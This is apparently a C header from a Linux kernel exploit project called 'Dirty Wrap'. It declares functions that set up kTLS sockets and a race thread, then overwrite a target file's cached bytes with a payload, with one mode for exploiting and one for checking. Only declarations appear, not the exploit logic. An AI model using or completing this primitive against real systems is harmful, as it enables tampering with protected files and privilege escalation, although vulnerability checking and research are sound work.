/*
 * SPDX-License-Identifier: MIT
 *
 * Dirty Wrap - shared kTLS page-cache write primitive.
 */

#ifndef DIRTYWRAP_UTILS_H
#define DIRTYWRAP_UTILS_H

#include <stddef.h>
#include <sys/types.h>

#define DIRTYWRAP_PAGE_SIZE 4096
#define DIRTYWRAP_DET_CHUNK_MAX 34
#define DIRTYWRAP_RACE_CHUNK_MAX 15

enum dirtywrap_init_result {
    DIRTYWRAP_INIT_OK = 0,
    DIRTYWRAP_INIT_UNAVAILABLE = 1,
    DIRTYWRAP_INIT_ERROR = -1,
};

enum dirtywrap_patch_result {
    DIRTYWRAP_PATCH_OK = 0,
    DIRTYWRAP_PATCH_TIMEOUT = 1,
};

/*
 * Set up the kTLS socket, pipe, socketpair and race helper thread.
 *
 * On failure, *failed_step (if non-NULL) names the failing operation and errno
 * is preserved. DIRTYWRAP_INIT_UNAVAILABLE means kTLS or TLS_TX could not be
 * enabled, so the primitive cannot run. DIRTYWRAP_INIT_ERROR is a runtime
 * error.
 */
int dirtywrap_init(const char **failed_step);

/*
 * Overwrite the cached bytes of target at base_off with payload.
 *
 * timeout_seconds == 0 retries until the payload is in place (exploit
 * behavior). A nonzero timeout bounds the attempt (checker behavior).
 *
 * Returns DIRTYWRAP_PATCH_OK once the cached bytes match the payload, or
 * DIRTYWRAP_PATCH_TIMEOUT if the deadline expires first. Fatal I/O or socket
 * errors terminate the process with an error message.
 */
int dirtywrap_patch_file(int target, off_t base_off,
                         const unsigned char *payload, size_t payload_len,
                         unsigned timeout_seconds);

#endif /* DIRTYWRAP_UTILS_H */
